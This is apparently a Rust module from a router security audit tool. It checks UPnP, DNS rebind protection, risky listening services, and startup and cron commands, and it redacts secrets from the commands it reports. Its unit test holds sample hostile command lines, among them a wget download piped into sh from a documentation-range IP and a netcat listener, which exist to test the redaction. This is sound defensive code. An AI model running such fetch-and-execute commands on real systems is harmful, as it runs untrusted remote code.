//! Other programs on the router.
use super::Report;
use crate::commands::secure::facts::Part;
use crate::commands::secure::finding::{Status, quote};
use std::collections::BTreeSet;

pub fn check(r: &mut Report) {
    upnp(r);
    rebind(r);
    risky(r);
    startup(r);
}

/// Whether a program has a socket; `None` when that cannot be told.
fn listens(r: &Report, programs: &[&str]) -> Option<bool> {
    let sockets = r.facts.sockets.known()?;
    if sockets
        .iter()
        .any(|s| programs.contains(&s.program.as_str()))
    {
        return Some(true);
    }
    sockets
        .iter()
        .all(|s| !s.program.is_empty())
        .then_some(false)
}

fn upnp(r: &mut Report) {
    const ID: &str = "upnp";
    if let Part::Unreadable(why) = r.facts.config("upnpd") {
        return r.skip(ID, why);
    }
    let running = listens(r, &["miniupnpd"]);
    let sections = r.facts.sections("upnpd", "upnpd");
    let Some(s) = sections.iter().find(|s| s.flag("enabled") != Some(false)) else {
        return match running {
            Some(false) => r.pass(ID, &["upnpd"], "UPnP and NAT-PMP are off"),
            Some(true) => {
                let found = "miniupnpd is running although it is switched off in the settings";
                r.add(ID, "", Status::Warn, found, "Run `service miniupnpd stop`.");
            }
            None => r.skip(ID, "it is off in the settings, but may still be running"),
        };
    };
    if s.flag("secure_mode") == Some(false) {
        let found = "UPnP lets every device open ports for any other device: `secure_mode` is off";
        let todo = "Set `secure_mode` to 1, or better switch UPnP off.";
        return r.add(ID, "", Status::Fail, found, todo);
    }
    let found =
        "UPnP or NAT-PMP is on: every program in the network can open ports to the internet";
    let todo = "Set `enabled` to 0 in upnpd unless a game console or similar needs it.";
    r.add(ID, "", Status::Warn, found, todo);
}

fn rebind(r: &mut Report) {
    const ID: &str = "dns-rebind";
    let sections = match r.facts.config("dhcp") {
        Part::Unreadable(why) => return r.skip(ID, why),
        _ => r.facts.sections("dhcp", "dnsmasq"),
    };
    if sections.is_empty() {
        return r.skip(
            ID,
            "dnsmasq has no settings; another DNS server has to be checked by hand",
        );
    }
    if sections
        .iter()
        .any(|s| s.flag("rebind_protection") == Some(false))
    {
        let found = "DNS rebind protection is off: a web page can reach devices in your network";
        let todo =
            "Set `rebind_protection` of dnsmasq to 1 and list exceptions in `rebind_domain`.";
        return r.add(ID, "", Status::Warn, found, todo);
    }
    r.pass(
        ID,
        &["dhcp"],
        "DNS answers with local addresses are rejected",
    );
}

/// Programs that were often attacked or send passwords in clear text, with a status for being
/// reachable from the local network.
const PROGRAMS: &[(&str, Status, &str)] = &[
    (
        "telnetd",
        Status::Warn,
        "Telnet sends the password in clear text; use SSH",
    ),
    (
        "vsftpd",
        Status::Warn,
        "FTP sends the password in clear text; use SFTP",
    ),
    (
        "pure-ftpd",
        Status::Warn,
        "FTP sends the password in clear text; use SFTP",
    ),
    (
        "proftpd",
        Status::Warn,
        "FTP sends the password in clear text; use SFTP",
    ),
    (
        "smbd",
        Status::Info,
        "keep it updated and off guest networks",
    ),
    (
        "ksmbd",
        Status::Info,
        "keep it updated and off guest networks",
    ),
    (
        "transmission-da",
        Status::Info,
        "give its web page a password",
    ),
    (
        "transmission-daemon",
        Status::Info,
        "give its web page a password",
    ),
    ("aria2c", Status::Info, "give its interface a secret"),
    (
        "minidlna",
        Status::Info,
        "everybody in the network can read its files",
    ),
    (
        "minidlnad",
        Status::Info,
        "everybody in the network can read its files",
    ),
    (
        "dockerd",
        Status::Fail,
        "whoever reaches it controls the router",
    ),
    (
        "ttyd",
        Status::Warn,
        "it is a terminal on a web page; give it a password",
    ),
    ("redis-server", Status::Warn, "bind it to 127.0.0.1"),
    ("mysqld", Status::Info, "bind it to 127.0.0.1"),
    ("mosquitto", Status::Info, "require a password"),
];

fn risky(r: &mut Report) {
    const ID: &str = "risky-services";
    let Some(sockets) = r.facts.sockets.known() else {
        return r.skip(ID, r.facts.sockets.reason());
    };
    let outside: Vec<_> = sockets.iter().filter(|s| !s.loopback()).collect();
    for (program, status, advice) in PROGRAMS {
        // ksmbd runs in the kernel and has no name.
        let ports: BTreeSet<u16> = outside
            .iter()
            .filter(|s| {
                s.program == *program
                    || *program == "ksmbd" && s.program.is_empty() && s.port == 445
            })
            .map(|s| s.port)
            .collect();
        if ports.is_empty() {
            continue;
        }
        let ports: Vec<String> = ports.iter().map(u16::to_string).collect();
        let found = format!("{program} listens on port {}: {advice}", ports.join(", "));
        let todo = "Stop the service if you do not use it. wan-port tells whether the internet reaches it.";
        r.add(ID, program, *status, found, todo);
    }
    let unnamed = outside
        .iter()
        .filter(|s| s.program.is_empty() && !matches!(s.port, 67 | 68 | 445 | 546 | 547));
    let unnamed: BTreeSet<String> = unnamed.map(|s| s.port.to_string()).collect();
    if !unnamed.is_empty() {
        let found = format!(
            "not checked: the programs on these ports are not known: {}",
            unnamed.into_iter().collect::<Vec<_>>().join(", ")
        );
        r.add(ID, "unknown", Status::Skip, found, "");
    }
    if !r.has(ID) {
        r.pass(ID, &[], "no program with a bad record is listening");
    }
}

/// A command for review: arguments can be passwords or tokens, so only paths and plain words
/// that cannot be one are shown.
fn summary(line: &str) -> String {
    let mut hidden = false;
    let mut out: Vec<&str> = vec![];
    let mut command = true;
    for word in line.split_whitespace() {
        let schedule = word
            .chars()
            .all(|c| c.is_ascii_digit() || "*/,-".contains(c))
            && word.len() < 12;
        let operator = matches!(
            word,
            "&" | "&&" | "||" | "|" | ";" | ">" | ">>" | "<" | "then" | "do" | "if"
        );
        let path = word.starts_with('/')
            && word
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "/._-".contains(c));
        let name = word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "/._-@".contains(c));
        let flag = word.len() == 2 && word.starts_with('-');
        if schedule && command || operator || path || flag || command && name {
            out.push(word);
            hidden = false;
        } else if !hidden {
            out.push("...");
            hidden = true;
        }
        command = operator || schedule && command;
    }
    out.join(" ")
}

fn startup(r: &mut Report) {
    let files = match &r.facts.startup {
        Part::Known(f) => f,
        other => {
            r.skip("startup", other.reason());
            r.skip("cron", other.reason());
            return;
        }
    };
    for (file, lines) in files {
        let cron = file.starts_with("/etc/crontabs/");
        let id = if cron { "cron" } else { "startup" };
        let commands = lines.iter().filter(|l| cron || l.as_str() != "exit 0");
        let commands: Vec<String> = commands.map(|l| quote(&summary(l))).collect();
        if commands.is_empty() {
            continue;
        }
        let what = if cron {
            "commands run on a schedule"
        } else {
            "commands run at startup"
        };
        let found = format!("{what} ({}): {}", quote(file), commands.join(", "));
        let todo = format!(
            "Look at the file and remove what you did not put there ({} lines).",
            commands.len()
        );
        r.add(id, file, Status::Info, found, todo);
    }
    for (id, found) in [
        ("startup", "rc.local runs nothing"),
        ("cron", "no scheduled commands"),
    ] {
        if !r.has(id) {
            r.add(id, "", Status::Pass, found, "");
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commands_are_shown_without_secrets() {
        for (line, shown) in [
            ("5 4 * * * /sbin/reboot", "5 4 * * * /sbin/reboot"),
            (
                "*/5 * * * * curl -s https://u:hunter2@example.org/up?token=abc >/dev/null",
                "*/5 * * * * curl -s ...",
            ),
            (
                "wget -q -O - http://198.51.100.1/x | sh",
                "wget -q -O ... | sh",
            ),
            ("mysql -phunter2 --password hunter2", "mysql ..."),
            (
                "TOKEN=hunter2 /root/x.sh hunter2 && nc -l 99",
                "... /root/x.sh ... && nc -l ...",
            ),
        ] {
            assert_eq!(summary(line), shown);
        }
    }
}
